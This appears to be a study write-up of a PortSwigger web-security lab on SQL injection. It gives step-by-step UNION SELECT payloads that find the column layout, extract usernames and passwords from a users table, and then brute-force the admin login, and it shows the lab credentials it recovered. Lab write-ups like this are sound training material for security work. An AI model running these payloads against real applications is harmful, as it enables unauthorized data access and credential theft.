## Concatenating Values in a Single Column

In some cases, when only one column with a string data type is available, we can concatenate multiple values using the appropriate database operator.

### Example (Oracle)

```sql
' UNION SELECT username || '~' || password FROM users--
```

This query returns concatenated data in the format `username~password`:
```
administrator~s3cure
wiener~peter
carlos~montoya
```

**Complete Reference:** https://portswigger.net/web-security/sql-injection/cheat-sheet

## Laboratory

**Description:** This laboratory contains a SQL injection vulnerability in the product category filter. The results are returned in the application's response, allowing a UNION attack to retrieve data from other tables.

**Objective:** Retrieve all usernames and passwords from the `users` table and use them to log in as administrator

**Procedure:**

1. **Identify the number of columns:**
   ```sql
   ' UNION SELECT NULL,NULL--  → Status 200 (success)
   ```
   We confirm that there are 2 columns.

2. **Identify the data types:**
   ```sql
   ' UNION SELECT 'a',NULL--   → Status 500 (1st column is not string)
   ```

3. **Check the second column:**
   ```sql
   ' UNION SELECT NULL,'a'--   → Status 200 (2nd column is string)
   ```

4. **Retrieve the passwords:**
   ```sql
   ' UNION SELECT NULL,password FROM users--
   ```
   Retrieved passwords:
   ```
   ootehe9n0c08brdcxz8r
   keeyc1zt2drb37498zrw
   1esp3beoq6kiuyw8it0v
   ```

5. **Brute-force the login:**
   - Navigate to the login page
   - Intercept the request with Burp Suite
   - Send to Intruder
   - Add the retrieved passwords as payload
   - Execute the attack and look for a 302 status code (successful redirect)

6. **Result:**
   Correct password for the administrator: `keeyc1zt2drb37498zrw`
